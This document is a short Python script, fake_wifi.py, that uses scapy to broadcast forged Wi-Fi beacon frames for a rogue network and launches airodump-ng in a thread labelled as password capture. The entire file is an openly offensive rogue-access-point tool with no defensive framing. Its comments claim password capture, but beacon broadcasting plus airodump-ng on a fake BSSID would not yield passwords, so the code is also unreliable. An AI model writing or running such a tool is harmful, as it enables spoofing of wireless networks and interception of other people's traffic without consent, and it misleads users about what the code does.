# fake_wifi.py

from scapy.all import *
import os
import time

# Function to start a fake WiFi network
def start_fake_wifi(ssid, channel):
    # Create a fake beacon frame
    dot11 = Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2="00:11:22:33:44:55", addr3="00:11:22:33:44:55")
    beacon = Dot11Beacon(cap="ESS+privacy")
    ssid_layer = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))
    rates = Dot11Elt(ID="Rates", info=b'\x82\x84\x8b\x96\x0c\x12\x18\x24')
    ds_param_set = Dot11Elt(ID="DSset", info=bytes([channel]))
    packet = RadioTap()/dot11/beacon/ssid_layer/rates/ds_param_set

    # Send the beacon frame in a loop
    while True:
        sendp(packet, iface="wlan0", inter=0.1, count=10)
        time.sleep(1)

# Function to capture passwords
def capture_passwords(interface):
    os.system(f"airodump-ng --bssid 00:11:22:33:44:55 -c {channel} -w capture {interface}")

if __name__ == "__main__":
    ssid = "FakeNetwork"
    channel = 6  # Change this to the desired channel

    # Start the fake WiFi network in a separate thread
    import threading
    wifi_thread = threading.Thread(target=start_fake_wifi, args=(ssid, channel))
    wifi_thread.daemon = True
    wifi_thread.start()

    # Capture passwords
    interface = "wlan0"  # Change this to your wireless interface
    capture_thread = threading.Thread(target=capture_passwords, args=(interface,))
    capture_thread.daemon = True
    capture_thread.start()

    # Keep the main thread alive
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("Stopping fake WiFi network and password capture.")
